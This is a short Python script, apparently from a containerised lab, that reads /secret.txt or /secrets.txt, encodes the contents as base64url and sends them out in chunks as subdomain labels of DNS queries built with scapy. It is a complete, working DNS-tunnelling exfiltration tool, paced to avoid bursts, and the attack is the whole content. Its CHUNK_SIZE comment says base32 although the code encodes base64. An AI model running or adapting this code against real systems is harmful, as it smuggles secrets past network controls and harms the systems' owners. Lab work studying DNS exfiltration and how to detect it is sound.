from scapy.all import IP, UDP, DNS, DNSQR, send
import base64, time, os, sys

TARGET_DNS_IP = os.environ.get("TARGET_DNS_IP", "172.28.10.2")  #dnsmasq container
BASE_DOMAIN   = os.environ.get("BASE_DOMAIN", "doesnotexist.com")
CHUNK_SIZE    = int(os.environ.get("CHUNK_SIZE", "50"))          # base32 chars per query
DELAY_SEC     = float(os.environ.get("DELAY_SEC", "0.01"))       # pacing

def read_secret():
    for path in ("/secret.txt", "/secrets.txt"):
        if os.path.exists(path):
            with open(path, "rb") as f:
                return f.read()
    print("ERROR: neither /secret.txt nor /secrets.txt found", file=sys.stderr)
    sys.exit(1)

def to_base64_url_no_pad(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).decode("ascii").rstrip("=")

def chunker(s: str, n: int):
    for i in range(0, len(s), n):
        yield s[i:i+n]

def main():
    data = read_secret()
    b64 = to_base64_url_no_pad(data)

    # Build chunks and send as DNS queries with ascending TxIDs
    seq = 1
    for chunk in chunker(b64, CHUNK_SIZE):
        txid_hex = f"{seq:04x}"     
        qname = f"{chunk}.{BASE_DOMAIN}"

        pkt = IP(dst=TARGET_DNS_IP)/UDP(sport=5353, dport=53)/DNS(
            id=seq, rd=1, qd=DNSQR(qname=qname, qtype="A", qclass="IN")
        )
        send(pkt, verbose=False)
        seq += 1
        time.sleep(DELAY_SEC)  # avoid bursts

if __name__ == "__main__":
    main()
